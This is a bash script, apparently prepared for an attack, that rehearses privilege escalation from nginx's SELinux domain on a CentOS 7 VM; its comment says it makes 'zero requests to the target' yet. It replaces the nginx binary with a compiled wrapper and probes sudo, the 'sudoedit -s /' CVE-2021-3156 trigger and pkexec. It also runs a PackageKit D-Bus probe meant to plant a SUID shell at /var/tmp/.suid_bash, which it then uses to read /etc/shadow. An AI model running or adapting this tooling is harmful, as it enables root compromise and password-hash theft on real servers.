#!/bin/bash
# PH10-VM310-HTTPD-REACH (2026-12-18): local-lab test of stage-II primitives from the
# nginx worker SELinux domain (httpd_t) on CentOS 7.9 / 3.10.0-1160, uid 1000.
# Only VPS-local KVM VM; zero requests to the target.
set -u
OUT=/tmp/wrap_out
REP=/tmp/httpd_reach_report.txt
exec > "$REP" 2>&1
echo "### date: $(date -u +%FT%TZ) kernel: $(uname -r) selinux: $(getenforce)"
echo "### rpm: $(rpm -q sudo polkit PackageKit nginx 2>&1 | tr '\n' ' ')"
echo "### sudo changelog CVE-2021-3156 entries: $(rpm -q --changelog sudo | grep -c 'CVE-2021-3156')  (>=1 => fixed build)"
echo "### httpd_tmp_exec: $(getsebool httpd_tmp_exec)"
echo "### kernel modules:"
for m in algif_aead algif_skcipher espintcp esp4 esp6 tls sctp xfrm_user; do
  f=$(modinfo -F filename "$m" 2>/dev/null) && echo "  $m: $f" || echo "  $m: ABSENT"
done
echo "### kernel config flags:"
grep -E "^CONFIG_(CRYPTO_USER_API_AEAD|CRYPTO_USER_API|TLS|SCTP|XFRM_USER|INET_ESP)=" /boot/config-$(uname -r) 2>/dev/null || echo "(config not readable)"
echo "### sesearch:"
echo "-- allow httpd_t sudo_exec_t file:"
sesearch -A -s httpd_t -t sudo_exec_t -c file 2>&1 | head -6
echo "-- type_transition from httpd_t to sudo_exec_t:"
sesearch -T -s httpd_t -t sudo_exec_t 2>&1 | head -6
echo "-- allow httpd_t rpm_script_tmp_t:"
sesearch -A -s httpd_t -t rpm_script_tmp_t 2>&1 | head -8
echo "-- allow httpd_t system_dbusd_t unix_stream_socket:"
sesearch -A -s httpd_t -t system_dbusd_t -c unix_stream_socket 2>&1 | head -6
echo "-- allow httpd_t shadow_t:"
sesearch -A -s httpd_t -t shadow_t 2>&1 | head -4
echo "-- boolean httpd_tmp_exec:"
sesearch -A -b httpd_tmp_exec 2>&1 | head -6

rm -rf "$OUT"; mkdir -p "$OUT"; chmod 777 "$OUT"
cp -f /tmp/pkgkit_probe_vm.py /tmp/pk_dummy.rpm /tmp/pk_payload.rpm "$OUT"/
cat > "$OUT/wrap.c" <<'EOF'
#include <unistd.h>
#include <stdio.h>
int main(void){
  if (setgid(1000) != 0) perror("setgid");
  if (setuid(1000) != 0) perror("setuid");
  execl("/bin/bash", "bash", "/tmp/wrap_out/cmd.sh", (char*)0);
  perror("execl");
  return 127;
}
EOF
cat > "$OUT/cmd.sh" <<'EOF'
#!/bin/bash
exec > /tmp/wrap_out/out.txt 2>&1
echo "== id =="; id; id -Z
echo "== pkexec version =="; timeout 5 pkexec --version 2>&1 | head -2
echo "== sudo -n id =="; timeout 5 sudo -n id 2>&1; echo "rc=$?"
echo "== sudoedit -s / =="; timeout 5 sudoedit -s / 2>&1 | head -3; echo "rc=$?"
echo "== dbus PackageKit probe =="
timeout 40 python /tmp/wrap_out/pkgkit_probe_vm.py /tmp/wrap_out/pk_dummy.rpm /tmp/wrap_out/pk_payload.rpm 2>&1
echo "== /var/tmp after probe =="; ls -lZ /var/tmp/.suid_bash 2>&1
echo "== exec suid payload from httpd_t =="; timeout 5 /var/tmp/.suid_bash -p -c 'id; id -Z; head -c 16 /etc/shadow; echo' 2>&1; echo "rc=$?"
echo "== done =="
EOF
chmod 755 "$OUT/cmd.sh"
gcc -O2 -o "$OUT/wrap" "$OUT/wrap.c" 2>&1 || { echo "gcc failed"; exit 1; }

systemctl stop nginx >/dev/null 2>&1
cp -a /usr/sbin/nginx /usr/sbin/nginx.real
install -m 755 "$OUT/wrap" /usr/sbin/nginx
restorecon -v /usr/sbin/nginx 2>&1
chcon -R -u system_u -t httpd_tmp_t "$OUT"
chmod -R a+rwX "$OUT"; chmod 777 "$OUT"
echo "### starting wrapper via systemd (timeout 70s)"
timeout 70 systemctl start nginx 2>&1; echo "systemctl rc=$?"
sleep 1
echo "### out.txt (ran in httpd_t):"
cat "$OUT/out.txt" 2>&1
echo "### recent AVC:"
ausearch -m avc -ts recent 2>/dev/null | tail -25 || true

echo "### restore"
systemctl stop nginx >/dev/null 2>&1
cp -a /usr/sbin/nginx.real /usr/sbin/nginx
restorecon -v /usr/sbin/nginx 2>&1
systemctl start nginx 2>&1
sleep 1
echo "nginx active: $(systemctl is-active nginx)"
ps -eo user,pid,label,args | grep -E "nginx" | grep -v grep
echo "suid payload file: $(ls -lZ /var/tmp/.suid_bash 2>&1)"
echo "### report end"
